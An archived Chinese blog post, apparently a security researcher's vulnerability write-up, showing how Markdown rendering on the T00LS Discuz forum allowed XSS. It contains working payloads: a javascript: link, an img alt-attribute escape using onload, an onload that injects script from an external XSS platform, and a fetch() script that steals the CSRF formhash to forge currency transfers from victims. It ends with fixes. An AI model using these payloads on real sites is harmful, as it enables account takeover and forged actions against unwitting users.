---
title: T00LS帖子正文XSS
author: Tuuu Nya
blog_name: Tuuu Nya's blog
blog_url: http://www.hackersb.cn/
source_url: http://www.hackersb.cn/hacker/235.html
published_at: '2017-06-27'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- hexo
- hexo-theme
- hexo-blog
- XSS
- t00ls
- markdown
summary: Security researcher
license: 版权归原作者所有
content_hash: sha256:fbb9534b92c84a6aa23ef426ef449181f382febae6b6629458c31960b891150e
---

> **原文标题**：T00LS帖子正文XSS
> **作者 / 博客**：Tuuu Nya（[Tuuu Nya's blog](http://www.hackersb.cn/)）
> **原文链接**：<http://www.hackersb.cn/hacker/235.html>
> **发布日期**：2017-06-27 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

T00LS在前段时间开启了markdown支持，这个漏洞也正是markdown的问题导致。

Markdown是一种可以使用普通文本编辑器编写的标记语言，通过简单的标记语法，它可以使普通文本内容具有一定的格式。

Markdown本身是一种标记语言，在网页上的应用也很简单，比如当我在markdown中输入`**加粗**`，那么经过转换之后，这个短句将会变成`加粗`。其实也是一系列的html转换，由此就会出现很多XSS的问题。

下面我结合T00LS的实例简单说一说Markdown的XSS漏洞。

## 最基础的栗子，点击触发XSS

很多人了解markdown以后，可能想到的第一个XSS就是这个。

我们知道markdown可以插入超链接。用法如下：

```
[王松的博客](http://www.hackersb.cn)
```

渲染出来的效果如下：

[王松的博客](http://www.hackersb.cn/)

那么如果我们使用伪协议呢？比如：

```
[XSS](javascript:alert(1))
```

![](./images/01.webp)

答案是可以弹框。然后我们弹出Cookies就会发现Discuz的cookies都设置了httponly，也就说说无法用javascript来获取cookies。

但是我们可以获取Discuz的formhash呀，在Discuz中，为了防止CSRF，几乎每个操作都使用了formhash，我们能获取到formhash，就可以操作当前账户几乎所有的动作了。

那么用js如何获取Dz的formhash呢？

在帖子正文页，我们可能会需要回帖，所以肯定会有formhash，如下：

![](./images/02.webp)

那就很简单了。

![](./images/03.webp)

获取到formhash以后，我们可以选择直接发送ajax请求来用formhash做点“有趣的事情”，比如发帖，转账？

## 高级一点，自动触发

在上面的操作中，我们需要被攻击者点击超链接才可以触发漏洞，那么我们能不能直接触发呢？

我们先来看看在markdown中如何使用图片吧。栗子如下：

```
![头像](https://www.t00ls.net/uc_server/data/avatar/000/01/08/66_avatar_middle.jpg)
```

渲染效果如下：

![头像](https://www.t00ls.net/uc_server/data/avatar/000/01/08/66_avatar_middle.jpg)

我们先来看看转换后的html长啥样吧：

![](./images/04.webp)

我们在`[]`中输入的内容变成了html中的`alt`，那么如果我们在这中间用双引号是否能够逃逸出来，加个onload或者onerror属性呢？

比如：

```
![头像" onload=alert(1)](https://www.t00ls.net/uc_server/data/avatar/000/01/08/66_avatar_middle.jpg)
```

输出结果如下：

![](./images/05.webp)

很明显alert后面多了一个双引号，所以我们简单改一下payload，注释掉后面：

```
![头像" onload=alert(1);//](https://www.t00ls.net/uc_server/data/avatar/000/01/08/66_avatar_middle.jpg)
```

然后刷新以后：

![](./images/06.webp)

果然执行了…… 这个时候已经自动触发了。

输出样式如下：

![](./images/07.webp)

一个能自动触发的XSS，可比需要点击的XSS威力大了许多。

但是在实战中我们要执行的js代码可能会非常长，所以在onload里面写js难免会很麻烦。

so 我们需要引入外部js。

## 再高级一些，引入外部js

这次我们直接点，payload如下：

```
![头像" onload=s=createElement('script');body.appendChild(s);s.src='外部js的url';//](https://www.t00ls.net/uc_server/data/avatar/000/01/08/66_avatar_middle.jpg)
```

比如我们引用一个弹出formhash的js：

![](./images/08.webp)

这里我用到了安全盒子的XSS平台，地址是x.secbox.cn

成功弹出formhash：

![](./images/09.webp)

## 实例：转走别人的Tubi

我们先来选一个目标，这里我就选择我们团队的核心大佬 @phithon 了。

为了不误伤其他小伙伴，我这里就编辑我以前的帖子，发给phithon师傅去看，从而触发XSS。

基本思路如下：

1. p神访问触发XSS
2. 获取formhash
3. ajax请求模拟赞赏帖子

这里选择赞赏贴子的原因是因为银行转账需要输入论坛密码，无法模拟转账，我们只是做漏洞演示，所以赞赏就够啦。

赞赏也是可以自定义tubi的，我们就来“偷”10个p神的tubi吧~

### payload编写

很简单的payload就不解释了，如下：

```
var formhash = document.getElementsByName('formhash')[0].value;
fetch("https://www.t00ls.net/misc.php?action=userrate&userratesubmit=yes&infloat=yes&inajax=1&inajax=1", {
  method: "POST",
  credentials: "include",
  headers: {
    "Content-Type": "application/x-www-form-urlencoded",
    "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
    "Accept-Encoding": "gzip, deflate, br",
    "Upgrade-Insecure-Requests": "1",
    "Connection": 'keep-alive',
  },
  body: "formhash=" + formhash + "&tid=39705&do=dashang&handlekey=userrate&score=%2B10&reason=thanks"
}).then(function(res) {
  if (res.ok) {
    alert("谢谢你的10Tubi！！！");
  }
}, function(e) {
  alert("Error submitting form!");
});
```

然后引入一下,即可“偷”tubi：

![](./images/10.webp)

那么我们现在把这个帖子发给phithon师傅去看。

![](./images/11.webp)

![](./images/12.webp)

![](./images/13.webp)

好了，我们现在再把这个url发给雨神：

![](./images/14.webp)

![](./images/15.webp)

战果：

![](./images/16.webp)

感谢phithon和lcy的1tubi，还有雨神的10tubi。

## 实例：蠕虫

不敢写，想想整个T00LS都弥漫着蠕虫的气息，我就觉得害怕。

## 漏洞修复及总结

markdown转换到html后，再进行一系列的过滤吧，html属性白名单什么的，也可以使用开源的项目，比如：<http://htmlpurifier.org/>

其实这个拿到Discuz的formhash能做的事情很多很多…… 比如置顶帖子，修改版规，等等，如果是有后台权限的管理员触发，或许还可以模拟后台的一些操作，危害是挺大的。

最后再次感谢phithon和lcy的1tubi，还有雨神的10tubi。

抱拳了老铁。
